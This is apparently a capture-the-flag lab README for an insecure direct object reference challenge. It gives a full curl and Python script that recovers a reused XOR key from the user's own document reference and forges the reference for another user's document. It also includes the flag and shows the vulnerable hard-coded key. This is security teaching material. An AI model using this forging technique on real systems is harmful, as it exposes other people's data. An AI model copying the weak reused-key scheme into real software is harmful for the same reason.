# Indirect Reference Bypass — Hard

**Category:** 05-idor
**Flag:** `FLAG{indirect_ref_hard_ok}`

## Objective

Documents are capability links now: holding a valid ref IS your
authorization, no separate ownership lookup. That design is fine — as
long as refs are actually unforgeable.

## Run

```bash
./run.sh   # port 13103
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13103/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13103/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")
MYREF=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['yourDocumentRef'])")

# recover the shared XOR key from your own known (id, ref) pair, then forge id=1's ref
FORGED=$(python3 -c "
myid='$MYID'.zfill(4); myref='$MYREF'
key = bytearray(int(myref[i:i+2],16) ^ ord(myid[i//2]) for i in range(0,len(myref),2))
target='0001'
print(''.join(format(ord(c) ^ key[i % len(key)], '02x') for i,c in enumerate(target)))
")

curl -s "http://localhost:13103/api/documents/ref/$FORGED" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
const XOR_KEY = 'LAB!';   // 🚨 same key, every token, every user
```

Every ref is `id XOR XOR_KEY`, hex-encoded. Registering reveals your
own `(id, ref)` pair — a known plaintext/ciphertext pair. XOR them
together and the key falls out immediately, because XOR encryption
with a reused key is only as strong as its secrecy, and the key was
never actually secret from anyone willing to look at their own data.
Once you have it, you can forge a ref for any id, including id 1.
